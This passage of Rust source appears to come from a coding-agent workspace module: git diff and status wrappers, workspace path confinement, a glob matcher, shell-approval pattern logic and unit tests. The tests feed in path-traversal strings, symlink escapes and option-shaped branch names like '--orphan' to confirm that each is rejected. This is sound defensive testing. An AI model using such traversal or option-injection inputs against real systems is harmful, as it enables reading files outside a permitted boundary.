            "--".to_owned(),
        ];
        if let Some(path) = &relative {
            cached.push(path.clone());
        }
        if let Ok(text) = self.run_git(root.clone(), cached).await {
            if !text.trim().is_empty() {
                parts.push(text);
            }
        }

        // 2. Unstaged half (worktree vs index).
        let mut worktree = vec![
            "diff".to_owned(),
            "--no-ext-diff".to_owned(),
            "--".to_owned(),
        ];
        if let Some(path) = &relative {
            worktree.push(path.clone());
        }
        if let Ok(text) = self.run_git(root.clone(), worktree).await {
            if !text.trim().is_empty() {
                parts.push(text);
            }
        }

        if !parts.is_empty() {
            return Ok(parts.join("\n"));
        }

        // 3. Untracked: no HEAD entry, no index entry, so neither diff above
        //    produced anything. Show the whole file as an addition.
        if let Some(path) = &relative {
            let absolute = resolve_at_root(&root, path)?;
            if absolute.is_file() {
                let bytes = Storage::bounded_read(&absolute, MAX_WORKSPACE_FILE_BYTES)?;
                let text = String::from_utf8_lossy(&bytes);
                let mut out = format!("diff --git a/{path} b/{path}\nnew file mode 100644\n--- /dev/null\n+++ b/{path}\n");
                let line_count = text.lines().count();
                if line_count > 0 {
                    out.push_str(&format!("@@ -0,0 +1,{line_count} @@\n"));
                    for line in text.lines() {
                        out.push('+');
                        out.push_str(line);
                        out.push('\n');
                    }
                }
                return Ok(out);
            }
        }
        Ok(String::new())
    }

    pub async fn git_log(&self, project_id: &str, path: Option<&str>) -> Result<String> {
        let root = self.project_root(project_id)?;
        let mut args = vec![
            "log".to_owned(),
            "--format=%H%x09%ad%x09%s".to_owned(),
            "--date=iso".to_owned(),
            "-n".to_owned(),
            "50".to_owned(),
        ];
        if let Some(path) = path {
            let path = resolve_at_root(&root, path)?;
            let path = relative_display(&root, &path)?;
            if !path.is_empty() {
                args.push("--".to_owned());
                args.push(path);
            }
        }
        self.run_git(root, args).await
    }

    pub async fn git_restore(&self, project_id: &str, path: &str) -> Result<()> {
        let root = self.project_root(project_id)?;
        let path = resolve_at_root(&root, path)?;
        let path = relative_display(&root, &path)?;
        let path = if path.is_empty() {
            ".".to_owned()
        } else {
            path
        };
        self.run_git(
            root,
            vec![
                "restore".to_owned(),
                "--worktree".to_owned(),
                "--".to_owned(),
                path,
            ],
        )
        .await?;
        Ok(())
    }

    async fn run_git(&self, root: PathBuf, args: Vec<String>) -> Result<String> {
        let output = run_process_bounded(
            "git",
            &args,
            Some(&root),
            GIT_TIMEOUT,
            CancellationToken::new(),
            DEFAULT_PROCESS_OUTPUT_LIMIT,
        )
        .await?;
        git_output(output)
    }
}

fn resolve_at_root(root: &Path, relative: &str) -> Result<PathBuf> {
    let relative = clean_relative(relative)?;
    let candidate = root.join(relative);
    if !candidate.starts_with(root) {
        return Err(error("path escapes workspace"));
    }
    ensure_confined(root, &candidate)?;
    Ok(candidate)
}

fn clean_relative(relative: &str) -> Result<PathBuf> {
    let path = Path::new(relative);
    if path.is_absolute() {
        return Err(error("absolute workspace paths are not allowed"));
    }
    let mut clean = PathBuf::new();
    for component in path.components() {
        match component {
            Component::Normal(part) => clean.push(part),
            Component::CurDir => {}
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(error("parent and rooted workspace paths are not allowed"));
            }
        }
    }
    Ok(clean)
}

/// Checks the existing target, or the nearest existing ancestor for a new path.
/// Canonicalization resolves every symlink in that existing portion.
fn ensure_confined(root: &Path, candidate: &Path) -> Result<()> {
    let mut existing = candidate;
    loop {
        match fs::symlink_metadata(existing) {
            Ok(_) => break,
            Err(e) if e.kind() == ErrorKind::NotFound => {
                existing = existing
                    .parent()
                    .ok_or_else(|| error("workspace path has no existing ancestor"))?;
            }
            Err(e) => return Err(e.into()),
        }
    }
    let canonical = fs::canonicalize(existing)?;
    if !canonical.starts_with(root) {
        return Err(error("path escapes workspace through a symlink"));
    }
    Ok(())
}

fn ensure_destination_absent(path: &Path) -> Result<()> {
    match fs::symlink_metadata(path) {
        Ok(_) => Err(error("destination already exists")),
        Err(e) if e.kind() == ErrorKind::NotFound => Ok(()),
        Err(e) => Err(e.into()),
    }
}

fn reject_root_mutation(root: &Path, path: &Path) -> Result<()> {
    if path == root {
        Err(error("workspace root cannot be moved, copied, or deleted"))
    } else {
        Ok(())
    }
}

fn copy_entry(root: &Path, source: &Path, target: &Path) -> Result<()> {
    let metadata = fs::symlink_metadata(source)?;
    let file_type = metadata.file_type();
    if file_type.is_symlink() {
        ensure_confined(root, source)?;
        let link_target = fs::read_link(source)?;
        let target_is_directory = fs::metadata(source)?.is_dir();
        recreate_symlink(&link_target, target, target_is_directory)?;
    } else if file_type.is_dir() {
        fs::create_dir(target)?;
        for entry in fs::read_dir(source)? {
            let entry = entry?;
            copy_entry(root, &entry.path(), &target.join(entry.file_name()))?;
        }
    } else if file_type.is_file() {
        fs::copy(source, target)?;
    } else {
        return Err(error("unsupported workspace file type"));
    }
    Ok(())
}

#[cfg(unix)]
fn recreate_symlink(source: &Path, target: &Path, _target_is_directory: bool) -> Result<()> {
    std::os::unix::fs::symlink(source, target)?;
    Ok(())
}

#[cfg(windows)]
fn recreate_symlink(source: &Path, target: &Path, target_is_directory: bool) -> Result<()> {
    if target_is_directory {
        std::os::windows::fs::symlink_dir(source, target)?;
    } else {
        std::os::windows::fs::symlink_file(source, target)?;
    }
    Ok(())
}

fn relative_display(root: &Path, path: &Path) -> Result<String> {
    let relative = path
        .strip_prefix(root)
        .map_err(|_| error("path escapes workspace"))?;
    Ok(relative
        .components()
        .filter_map(|component| match component {
            Component::Normal(part) => Some(part.to_string_lossy()),
            _ => None,
        })
        .collect::<Vec<_>>()
        .join("/"))
}


/// Match a repo-relative path against a glob pattern.
///
/// Hand-rolled rather than pulling in a regex/glob crate for four rules, and it
/// gives exactly the semantics a coding agent needs:
///   `**`   — any number of path segments (including zero)
///   `*`    — any run of characters WITHIN a segment
///   `?`    — one character within a segment
/// Matching is case-sensitive on the path, because the underlying filesystem
/// may be (`src/Main.rs` is a different file from `src/main.rs` on Linux).
fn glob_matcher(pattern: &str) -> impl Fn(&str) -> bool {
    let pat: Vec<char> = pattern.chars().collect();
    move |path: &str| {
        let hay: Vec<char> = path.chars().collect();
        glob_match(&pat, &hay)
    }
}

/// Recursive matcher over char slices, segment-aware.
fn glob_match(pat: &[char], hay: &[char]) -> bool {
    if pat.is_empty() {
        return hay.is_empty();
    }
    // "**" — match across separators, including zero segments.
    if pat.len() >= 2 && pat[0] == '*' && pat[1] == '*' {
        let rest = if pat.len() >= 3 && pat[2] == '/' { &pat[3..] } else { &pat[2..] };
        // Zero segments: "**/x.rs" also matches "x.rs".
        if glob_match(rest, hay) {
            return true;
        }
        for i in 0..hay.len() {
            if glob_match(rest, &hay[i + 1..]) {
                return true;
            }
        }
        return false;
    }
    match pat[0] {
        '*' => {
            // Within a segment only: stop at '/'.
            let mut i = 0;
            loop {
                if glob_match(&pat[1..], &hay[i..]) {
                    return true;
                }
                if i >= hay.len() || hay[i] == '/' {
                    return false;
                }
                i += 1;
            }
        }
        '?' => !hay.is_empty() && hay[0] != '/' && glob_match(&pat[1..], &hay[1..]),
        c => !hay.is_empty() && hay[0] == c && glob_match(&pat[1..], &hay[1..]),
    }
}


/// Expand a leading `~` (or `$HOME`) to the user's home directory. Grants are
/// stored canonically, but users type `~/reference`, and opencode accepts the
/// same shorthands.
fn expand_home(value: &str) -> PathBuf {
    let home = std::env::var_os("USERPROFILE")
        .or_else(|| std::env::var_os("HOME"))
        .map(PathBuf::from);
    let trimmed = value.trim();
    let rest = trimmed
        .strip_prefix("~/")
        .or_else(|| trimmed.strip_prefix("~\\"))
        .or_else(|| trimmed.strip_prefix("$HOME/"))
        .or_else(|| trimmed.strip_prefix("$HOME\\"));
    match (home, rest) {
        (Some(home), Some(rest)) => home.join(rest),
        (Some(home), None) if trimmed == "~" || trimmed == "$HOME" => home,
        (_, _) => PathBuf::from(trimmed),
    }
}

/// The durable pattern a command would save, or None when it should not be
/// saveable at all.
///
/// Refuses to derive a pattern from anything composed — `;`, `&&`, `|`, `$(`
/// and redirection mean the user approved a SEQUENCE, and saving a prefix of a
/// sequence would authorise the whole thing by accident. Those stay one-shot.
pub fn shell_approval_pattern(command: &str) -> Option<String> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return None;
    }
    for composed in [";", "&&", "||", "|", "&", "$(", "`", ">", "<", "\n"] {
        if trimmed.contains(composed) {
            return None;
        }
    }
    let words: Vec<&str> = trimmed.split_whitespace().collect();
    if words.is_empty() {
        return None;
    }
    // Keep the program plus bare subcommands/arguments. Stop at the first
    // token that is a flag with an inline value, a path, or a quoted string —
    // those identify the OPERAND, not the action, and including them would
    // make the saved pattern so specific it never matches again.
    let mut kept: Vec<&str> = vec![words[0]];
    for word in words.iter().skip(1) {
        let looks_like_operand = word.starts_with('-')
            || word.starts_with('"')
            || word.starts_with('\'')
            || word.contains('/')
            || word.contains('\\')
            || word.contains('=')
            || word.contains('.');
        if looks_like_operand {
            break;
        }
        kept.push(word);
        // Two words is enough identity: "npm test", "cargo build", "git commit".
        if kept.len() == 2 {
            break;
        }
    }
    Some(kept.join(" "))
}

/// Does a saved pattern authorise this command?
///
/// Word-boundary PREFIX: the pattern must cover whole leading words, so
/// "npm test" matches "npm test --watch" but not "npm testing".
pub fn shell_approval_matches(pattern: &str, command: &str) -> bool {
    let pattern = pattern.trim();
    let command = command.trim();
    if pattern.is_empty() {
        return false;
    }
    if !command.starts_with(pattern) {
        return false;
    }
    match command[pattern.len()..].chars().next() {
        None => true,
        Some(c) => c.is_whitespace(),
    }
}

fn is_ignored_directory(name: &std::ffi::OsStr) -> bool {
    name == ".git" || name == "node_modules" || name == "target"
}

fn search_excerpt(line: &str, match_start: usize) -> String {
    if line.len() <= MAX_SEARCH_EXCERPT_BYTES {
        return line.to_owned();
    }
    let mut start = match_start.saturating_sub(MAX_SEARCH_EXCERPT_BYTES / 2);
    while start > 0 && !line.is_char_boundary(start) {
        start -= 1;
    }
    let mut end = (start + MAX_SEARCH_EXCERPT_BYTES).min(line.len());
    while end < line.len() && !line.is_char_boundary(end) {
        end += 1;
    }
    let mut excerpt = String::new();
    if start > 0 {
        excerpt.push('…');
    }
    excerpt.push_str(&line[start..end]);
    if end < line.len() {
        excerpt.push('…');
    }
    excerpt
}

/// Parse `git status --porcelain=v1 -z`-style output. We ask for the non-`-z`
/// form, so a rename arrives as `R  old -> new` on one line; `-z` would split
/// it across a NUL and lose the arrow. Paths are repo-relative and use `/`.
fn parse_porcelain(raw: &str) -> Vec<GitChange> {
    let mut changes = Vec::new();
    for line in raw.lines() {
        // "XY <path>": two status columns, then a space.
        if line.len() < 3 {
            continue;
        }
        let mut chars = line.chars();
        let x = chars.next().unwrap_or(' ');
        let y = chars.next().unwrap_or(' ');
        let rest = &line[2..];
        let path_part = rest.strip_prefix(' ').unwrap_or(rest);
        // Renames/copies carry "old -> new"; keep both so the UI can show
        // where a file came from.
        let (from, path) = match path_part.split_once(" -> ") {
            Some((old, new)) => (Some(old.to_owned()), new.to_owned()),
            None => (None, path_part.to_owned()),
        };
        let untracked = x == '?' && y == '?';
        let conflicted = matches!((x, y), ('U', _) | (_, 'U') | ('A', 'A') | ('D', 'D'));
        // The X column is the INDEX, the Y column the WORKING TREE. A space
        // means "unchanged in that scope" — that is what distinguishes staged
        // from unstaged, and conflating them is the classic status bug.
        changes.push(GitChange {
            path,
            from,
            staged: x != ' ' && x != '?' && !conflicted,
            unstaged: y != ' ' && y != '?' && !conflicted,
            untracked,
            conflicted,
            added: 0,
            removed: 0,
        });
    }
    changes
}

fn git_output(output: ProcessOutput) -> Result<String> {
    if output.success {
        return Ok(output.stdout);
    }
    let detail = if output.stderr.trim().is_empty() {
        output.stdout.trim()
    } else {
        output.stderr.trim()
    };
    let code = output
        .exit_code
        .map(|code| code.to_string())
        .unwrap_or_else(|| "terminated by signal".to_owned());
    let truncated = if output.stdout_truncated || output.stderr_truncated {
        " (output truncated)"
    } else {
        ""
    };
    Err(error(format!(
        "git failed with status {code}: {detail}{truncated}"
    )))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::Project;
    use tempfile::TempDir;

    struct Fixture {
        _temp: TempDir,
        workspace: FileTree,
        root: PathBuf,
    }

    fn fixture() -> Fixture {
        let temp = tempfile::tempdir().unwrap();
        let root = temp.path().join("project");
        fs::create_dir(&root).unwrap();
        let storage = Arc::new(Storage::new(temp.path().join("app-data")).unwrap());
        storage
            .save_project(&Project {
                id: "project".to_owned(),
                name: "Project".to_owned(),
                path: root.to_string_lossy().into_owned(),
                created_at: "now".to_owned(),
                updated_at: "now".to_owned(),
                extra: Default::default(),
            })
            .unwrap();
        Fixture {
            _temp: temp,
            workspace: FileTree::new(storage),
            root,
        }
    }

    #[test]
    fn shell_commands_run_without_asking_by_default() {
        let fixture = fixture();
        // The default matters: a fresh project must not greet the user with a
        // prompt for every `ls`, which is what made the tool unusable.
        assert_eq!(
            fixture.workspace.shell_approval_mode("project"),
            ShellApprovalMode::Auto
        );
    }

    #[test]
    fn shell_approval_mode_round_trips_per_project() {
        let fixture = fixture();
        fixture
            .workspace
            .set_shell_approval_mode("project", ShellApprovalMode::Ask)
            .unwrap();
        assert_eq!(
            fixture.workspace.shell_approval_mode("project"),
            ShellApprovalMode::Ask
        );

        // A different project is unaffected: the setting is per project.
        assert_eq!(
            fixture.workspace.shell_approval_mode("other"),
            ShellApprovalMode::Auto
        );

        fixture
            .workspace
            .set_shell_approval_mode("project", ShellApprovalMode::Auto)
            .unwrap();
        assert_eq!(
            fixture.workspace.shell_approval_mode("project"),
            ShellApprovalMode::Auto
        );
    }

    #[test]
    fn unknown_approval_mode_falls_back_to_auto() {
        // A hand-edited or corrupt value must land on the working default, not
        // leave the user stuck behind a gate they never chose.
        assert_eq!(ShellApprovalMode::parse("ASK"), ShellApprovalMode::Ask);
        assert_eq!(ShellApprovalMode::parse("  ask  "), ShellApprovalMode::Ask);
        for value in ["", "yes", "auto", "garbage"] {
            assert_eq!(ShellApprovalMode::parse(value), ShellApprovalMode::Auto);
        }
    }

    #[test]
    fn rejects_absolute_and_parent_traversal_paths() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("outside.txt");
        fs::write(&outside, "secret").unwrap();

        let absolute = outside.to_string_lossy().into_owned();
        assert!(fixture.workspace.read("project", &absolute).is_err());
        assert!(fixture.workspace.read("project", "../outside.txt").is_err());
        assert!(fixture
            .workspace
            .write("project", "nested/../../outside.txt", "changed")
            .is_err());
        assert!(fixture
            .workspace
            .delete("project", "../outside.txt")
            .is_err());
        assert_eq!(fs::read_to_string(outside).unwrap(), "secret");
    }

    #[test]
    fn rejects_symlink_escape_where_supported() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("outside");
        fs::create_dir(&outside).unwrap();
        fs::write(outside.join("secret.txt"), "secret").unwrap();
        let link = fixture.root.join("escape");

        #[cfg(unix)]
        let created = std::os::unix::fs::symlink(&outside, &link).is_ok();
        #[cfg(windows)]
        let created = std::os::windows::fs::symlink_dir(&outside, &link).is_ok();
        if !created {
            return;
        }

        assert!(fixture
            .workspace
            .read("project", "escape/secret.txt")
            .is_err());
        assert!(fixture
            .workspace
            .write("project", "escape/new.txt", "changed")
            .is_err());
        assert!(fixture.workspace.list("project", Some("escape")).is_err());
        assert!(!outside.join("new.txt").exists());
    }

    #[test]
    fn filesystem_operations_and_search_use_real_files() {
        let fixture = fixture();
        fixture
            .workspace
            .write("project", "nested/note.txt", "first\nneedle here\n")
            .unwrap();
        assert_eq!(
            fixture
                .workspace
                .read("project", "nested/note.txt")
                .unwrap(),
            "first\nneedle here\n"
        );
        let entries = fixture.workspace.list("project", Some("nested")).unwrap();
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].path, "nested/note.txt");

        fixture.workspace.mkdir("project", "moved").unwrap();
        fixture
            .workspace
            .move_path("project", "nested/note.txt", "moved/note.txt")
            .unwrap();
        fixture
            .workspace
            .copy("project", "moved/note.txt", "copied.txt")
            .unwrap();
        fixture
            .workspace
            .delete("project", "moved/note.txt")
            .unwrap();
        assert_eq!(
            fixture.workspace.read("project", "copied.txt").unwrap(),
            "first\nneedle here\n"
        );

        for directory in [".git", "node_modules", "target"] {
            fixture
                .workspace
                .write(
                    "project",
                    &format!("{directory}/ignored.txt"),
                    "needle ignored",
                )
                .unwrap();
        }
        let matches = fixture
            .workspace
            .search("project", "needle", Some(10))
            .unwrap();
        assert_eq!(matches.len(), 1);
        assert_eq!(matches[0].path, "copied.txt");
        assert_eq!(matches[0].line_number, 2);
        assert_eq!(matches[0].column, 1);
    }

    /// The two status columns are the whole contract: X = index, Y = working
    /// tree. Conflating them makes staged work look dirty (or worse, makes a
    /// clean file look modified), so each column is pinned here.
    #[test]
    fn porcelain_status_separates_index_from_working_tree() {
        let raw = "M  src/staged.rs\n M src/dirty.rs\nMM src/both.rs\n?? new.txt\n";
        let changes = parse_porcelain(raw);
        assert_eq!(changes.len(), 4);

        assert_eq!(changes[0].path, "src/staged.rs");
        assert!(changes[0].staged && !changes[0].unstaged, "X only = staged");

        assert_eq!(changes[1].path, "src/dirty.rs");
        assert!(!changes[1].staged && changes[1].unstaged, "Y only = unstaged");

        assert!(changes[2].staged && changes[2].unstaged, "MM = both");

        assert!(changes[3].untracked);
        assert!(!changes[3].staged && !changes[3].unstaged, "untracked is neither column");
    }

    #[test]
    fn porcelain_status_handles_renames_deletes_and_conflicts() {
        let raw = "R  old/name.rs -> new/name.rs\n D gone.rs\nUU conflict.rs\n";
        let changes = parse_porcelain(raw);
        assert_eq!(changes[0].path, "new/name.rs", "destination is the path");
        assert_eq!(changes[0].from.as_deref(), Some("old/name.rs"));
        assert!(changes[0].staged);

        assert_eq!(changes[1].path, "gone.rs");
        assert!(changes[1].unstaged, "deleted in the working tree");

        assert!(changes[2].conflicted, "UU is a conflict, not a plain edit");
        assert!(!changes[2].staged && !changes[2].unstaged, "conflicts are their own state");
    }

    #[test]
    fn porcelain_status_ignores_blank_and_malformed_lines() {
        assert!(parse_porcelain("").is_empty());
        assert!(parse_porcelain("\n\n").is_empty());
        assert!(parse_porcelain("M").is_empty(), "too short to carry a path");
    }


    /// End-to-end against a REAL repository: a plain folder must report
    /// "not a repository" (not an error), and a real repo must report its
    /// branch and changes. The parser tests above cover the format; this one
    /// covers the git invocation, the cwd, and the not-a-repo softening.
    #[tokio::test]
    async fn git_status_summary_handles_plain_folders_and_real_repos() {
        let fixture = fixture();

        // 1. Plain folder → quiet "not a repository", never an error.
        let plain = fixture
            .workspace
            .git_status_summary("project")
            .await
            .expect("a non-repo must not error");
        assert!(!plain.is_repository);
        assert!(plain.changes.is_empty());

        // 2. Real repo → branch + one modified file.
        let run = |args: &[&str]| {
            std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
        };
        if run(&["init"]).is_err() {
            return; // git unavailable on this machine; the plain-folder case still ran
        }
        let _ = run(&["config", "user.email", "t@example.com"]);
        let _ = run(&["config", "user.name", "T"]);
        fs::write(fixture.root.join("tracked.txt"), "one\n").unwrap();
        let _ = run(&["add", "tracked.txt"]);
        let _ = run(&["commit", "-m", "init"]);
        fs::write(fixture.root.join("tracked.txt"), "two\n").unwrap();
        fs::write(fixture.root.join("fresh.txt"), "new\n").unwrap();

        let status = fixture
            .workspace
            .git_status_summary("project")
            .await
            .expect("a real repo must report");
        assert!(status.is_repository, "git init must be detected");
        assert!(status.branch.is_some(), "a committed repo has a branch");
        let paths: Vec<&str> = status.changes.iter().map(|c| c.path.as_str()).collect();
        assert!(paths.contains(&"tracked.txt"), "modified file missing: {paths:?}");
        assert!(paths.contains(&"fresh.txt"), "untracked file missing: {paths:?}");
        assert!(
            status.changes.iter().any(|c| c.path == "fresh.txt" && c.untracked),
            "fresh.txt must be untracked"
        );
    }


    /// The three cases `git diff` alone renders as an EMPTY panel — each one
    /// a real user-visible bug ("I click the file and see nothing"):
    ///   staged-only, untracked, and partially staged.
    #[tokio::test]
    async fn git_diff_shows_staged_and_untracked_files() {
        let fixture = fixture();
        let run = |args: &[&str]| {
            std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
        };
        if run(&["init", "-q"]).is_err() {
            return; // git unavailable
        }
        let _ = run(&["config", "user.email", "t@example.com"]);
        let _ = run(&["config", "user.name", "T"]);

        fs::write(fixture.root.join("staged.txt"), "one\n").unwrap();
        let _ = run(&["add", "staged.txt"]);
        let _ = run(&["commit", "-q", "-m", "init"]);

        // Staged-only: the change is in the INDEX, the worktree matches it.
        fs::write(fixture.root.join("staged.txt"), "one\nTWO\n").unwrap();
        let _ = run(&["add", "staged.txt"]);
        let staged = fixture
            .workspace
            .git_diff("project", Some("staged.txt"))
            .await
            .unwrap();
        assert!(
            staged.contains("+TWO"),
            "a staged-only change must be visible; got {staged:?}"
        );

        // Untracked: git does not diff it at all, so the row must still show
        // the whole file as an addition.
        fs::write(fixture.root.join("fresh.txt"), "brand new\n").unwrap();
        let untracked = fixture
            .workspace
            .git_diff("project", Some("fresh.txt"))
            .await
            .unwrap();
        assert!(
            untracked.contains("+brand new"),
            "an untracked file must render as an addition; got {untracked:?}"
        );

        // Partially staged: BOTH halves belong in the answer.
        fs::write(fixture.root.join("staged.txt"), "one\nTWO\nthree\n").unwrap();
        let partial = fixture
            .workspace
            .git_diff("project", Some("staged.txt"))
            .await
            .unwrap();
        assert!(partial.contains("+TWO"), "staged half present");
        assert!(partial.contains("+three"), "worktree half present");
    }


    /// Counts must come from BOTH halves: a staged edit plus a later worktree
    /// edit are different lines, and `--numstat` reports one side per call.
    /// An untracked file has no diff at all, so its whole content counts.
    #[tokio::test]
    async fn git_status_summary_counts_added_and_removed_lines() {
        let fixture = fixture();
        let run = |args: &[&str]| {
            std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
        };
        if run(&["init", "-q"]).is_err() {
            return;
        }
        let _ = run(&["config", "user.email", "t@example.com"]);
        let _ = run(&["config", "user.name", "T"]);
        fs::write(fixture.root.join("f.txt"), "a\nb\nc\n").unwrap();
        let _ = run(&["add", "f.txt"]);
        let _ = run(&["commit", "-q", "-m", "init"]);

        // Staged: replace 1 line with 1 line (+1 / -1).
        fs::write(fixture.root.join("f.txt"), "a\nB\nc\n").unwrap();
        let _ = run(&["add", "f.txt"]);
        // Worktree: append 2 more lines on top of the staged state (+2 / -0).
        fs::write(fixture.root.join("f.txt"), "a\nB\nc\nd\ne\n").unwrap();
        // Untracked: 3 lines, all added.
        fs::write(fixture.root.join("new.txt"), "x\ny\nz\n").unwrap();

        let status = fixture.workspace.git_status_summary("project").await.unwrap();
        let tracked = status.changes.iter().find(|c| c.path == "f.txt").unwrap();
        assert_eq!(tracked.added, 3, "staged +1 plus worktree +2");
        assert_eq!(tracked.removed, 1, "staged -1");

        let fresh = status.changes.iter().find(|c| c.path == "new.txt").unwrap();
        assert!(fresh.untracked);
        assert_eq!(fresh.added, 3, "an untracked file counts its own lines");
        assert_eq!(fresh.removed, 0);
    }


    /// A branch name from the UI must never reach git as an OPTION. The list
    /// check is what makes that safe, so it is pinned here: an unknown name is
    /// rejected before any git call, and a known one switches.
    #[tokio::test]
    async fn git_switch_branch_rejects_unknown_names_and_switches_known_ones() {
        let fixture = fixture();
        let run = |args: &[&str]| {
            std::process::Command::new("git")
                .args(args)
                .current_dir(&fixture.root)
                .output()
        };
        if run(&["init", "-q"]).is_err() {
            return;
        }
        let _ = run(&["config", "user.email", "t@example.com"]);
        let _ = run(&["config", "user.name", "T"]);
        fs::write(fixture.root.join("a.txt"), "a\n").unwrap();
        let _ = run(&["add", "a.txt"]);
        let _ = run(&["commit", "-q", "-m", "init"]);
        let _ = run(&["branch", "feature/x"]);

        // Unknown / option-shaped names are refused without invoking git.
        assert!(fixture
            .workspace
            .git_switch_branch("project", "--orphan")
            .await
            .is_err());
        assert!(fixture
            .workspace
            .git_switch_branch("project", "-f")
            .await
            .is_err());
        assert!(fixture
            .workspace
            .git_switch_branch("project", "nope")
            .await
            .is_err());

        // A real branch switches, and the status reflects it.
        fixture
            .workspace
            .git_switch_branch("project", "feature/x")
            .await
            .expect("a listed branch must switch");
        let status = fixture.workspace.git_status_summary("project").await.unwrap();
        assert_eq!(status.branch.as_deref(), Some("feature/x"));
        assert!(status.branches.iter().any(|b| b == "feature/x"));
    }


    /// Search must stay INSIDE the project root. Scoping is done by
    /// `project_root(project_id)`; this pins that a file sitting beside the
    /// project (a sibling directory) is never walked.
    #[test]
    fn search_does_not_leave_the_project_root() {
        let fixture = fixture();
        fixture
            .workspace
            .write("project", "inside.txt", "needle inside\n")
            .unwrap();
        // A sibling of the project directory, NOT inside it.
        let sibling = fixture.root.parent().unwrap().join("sibling");
        fs::create_dir_all(&sibling).unwrap();
        fs::write(sibling.join("outside.txt"), "needle outside\n").unwrap();

        let hits = fixture
            .workspace
            .search("project", "needle", None)
            .expect("search must succeed");
        let paths: Vec<&str> = hits.iter().map(|m| m.path.as_str()).collect();
        assert!(paths.iter().any(|p| *p == "inside.txt"), "inside file found: {paths:?}");
        assert!(
            !paths.iter().any(|p| p.contains("outside")),
            "search escaped the project root: {paths:?}"
        );
    }

    /// `glob` must match FILE NAMES, not file contents. The tool named "glob"
    /// was wired to the content-search implementation, so asking for
    /// "*.rs" grep-ed the literal text `*.rs` through every file and returned
    /// "No matches found" — which reads as an empty project.
    #[test]
    fn glob_matches_file_names_while_grep_matches_contents() {
        let fixture = fixture();
        fixture.workspace.write("project", "src/main.rs", "fn main() {}\n").unwrap();
        fixture.workspace.write("project", "src/lib.rs", "pub fn x() {}\n").unwrap();
        fixture.workspace.write("project", "notes.md", "see main for details\n").unwrap();

        let globbed = fixture
            .workspace
            .glob("project", "*.rs", None)
            .expect("glob must succeed");
        let names: Vec<&str> = globbed.iter().map(|m| m.path.as_str()).collect();
        assert!(names.contains(&"src/main.rs"), "glob found .rs files: {names:?}");
        assert!(names.contains(&"src/lib.rs"));
        assert!(!names.contains(&"notes.md"), "glob must not match non-.rs: {names:?}");

        let grepped = fixture
            .workspace
            .search("project", "details", None)
            .expect("grep must succeed");
        assert!(grepped.iter().any(|m| m.path == "notes.md"), "grep finds content");
    }


    /// The patterns a user actually types, verified end-to-end through
    /// `glob()` (which prefixes `**/` for unanchored patterns). A hand-written
    /// mirror of the matcher is not proof — this runs the real code.
    #[test]
    fn glob_patterns_behave_the_way_agents_expect() {
        let fixture = fixture();
        for (path, body) in [
            ("src/main.rs", "fn main() {}"),
            ("src/deep/nested.rs", "fn n() {}"),
            ("root.rs", "fn r() {}"),
            ("notes.md", "text"),
            ("package.json", "{}"),
        ] {
            fixture.workspace.write("project", path, body).unwrap();
        }
        let glob = |pattern: &str| -> Vec<String> {
            fixture
                .workspace
                .glob("project", pattern, None)
                .unwrap()
                .into_iter()
                .map(|m| m.path)
                .collect()
        };

        // Bare pattern = any depth (what a user means by "*.rs").
        let rs = glob("*.rs");
        assert!(rs.contains(&"src/main.rs".to_string()), "any depth: {rs:?}");
        assert!(rs.contains(&"src/deep/nested.rs".to_string()), "nested: {rs:?}");
        assert!(rs.contains(&"root.rs".to_string()), "root: {rs:?}");
        assert!(!rs.contains(&"notes.md".to_string()), "extension filter: {rs:?}");

        // Anchored: one level only.
        let one = glob("src/*.rs");
        assert_eq!(one, vec!["src/main.rs".to_string()], "src/*.rs = one level");

        // `**` crosses separators.
        let deep = glob("src/**/*.rs");
        assert!(deep.contains(&"src/deep/nested.rs".to_string()), "** crosses: {deep:?}");

        // Exact filename, any depth.
        let exact = glob("main.rs");
        assert_eq!(exact, vec!["src/main.rs".to_string()], "exact name");

        // Root-only JSON still matches `**/*.json`.
        assert!(glob("**/*.json").contains(&"package.json".to_string()));

        // A pattern that matches nothing says so instead of erroring.
        assert!(glob("*.nope").is_empty());
    }


    /// External reads are DENIED by default, allowed only inside a grant, and
    /// read-only. The three cases are the whole contract, so each is pinned.
    #[test]
    fn external_reads_require_a_grant() {
        let fixture = fixture();
        let outside = fixture.root.parent().unwrap().join("reference");
        fs::create_dir_all(&outside).unwrap();
        let doc = outside.join("spec.md");
        fs::write(&doc, "the spec").unwrap();

        // 1. No grant → named denial, not a generic failure.
        let denied = fixture
            .workspace
            .read_external("project", &doc.to_string_lossy())
            .expect_err("an ungranted external read must fail");
        let text = format!("{denied}");
        assert!(
            text.contains("EXTERNAL_DENIED"),
            "the denial must be actionable: {text}"
        );
        assert!(text.contains("reference"), "it names the directory: {text}");

        // 2. Grant the directory → the read works.
        fixture
            .workspace
            .grant_external_directory("project", &outside.to_string_lossy(), Access::Read)
            .expect("granting an existing directory must succeed");
        assert_eq!(
            fixture.workspace.read_external("project", &doc.to_string_lossy()).unwrap(),
            "the spec"
        );

        // 3. A grant is a BOUNDARY: a sibling of the granted dir is still denied.
        let other = fixture.root.parent().unwrap().join("elsewhere");
        fs::create_dir_all(&other).unwrap();
        let secret = other.join("secret.txt");
        fs::write(&secret, "nope").unwrap();
        assert!(
            fixture.workspace.read_external("project", &secret.to_string_lossy()).is_err(),
            "a grant must not widen to siblings"
        );

        // 4. Revoking closes the door again.
        fixture
            .workspace
            .revoke_external_directory("project", &outside.to_string_lossy())
            .unwrap();
        assert!(fixture.workspace.read_external("project", &doc.to_string_lossy()).is_err());
    }

    /// A `..` inside a granted tree cannot climb back out of the grant.
    #[test]
    fn external_grant_cannot_be_escaped_with_parent_segments() {
        let fixture = fixture();
        let granted = fixture.root.parent().unwrap().join("docs");
        let sibling = fixture.root.parent().unwrap().join("private");
        fs::create_dir_all(&granted).unwrap();
        fs::create_dir_all(&sibling).unwrap();
        fs::write(sibling.join("key.txt"), "secret").unwrap();
        fixture
            .workspace
            .grant_external_directory("project", &granted.to_string_lossy(), Access::Read)
            .unwrap();

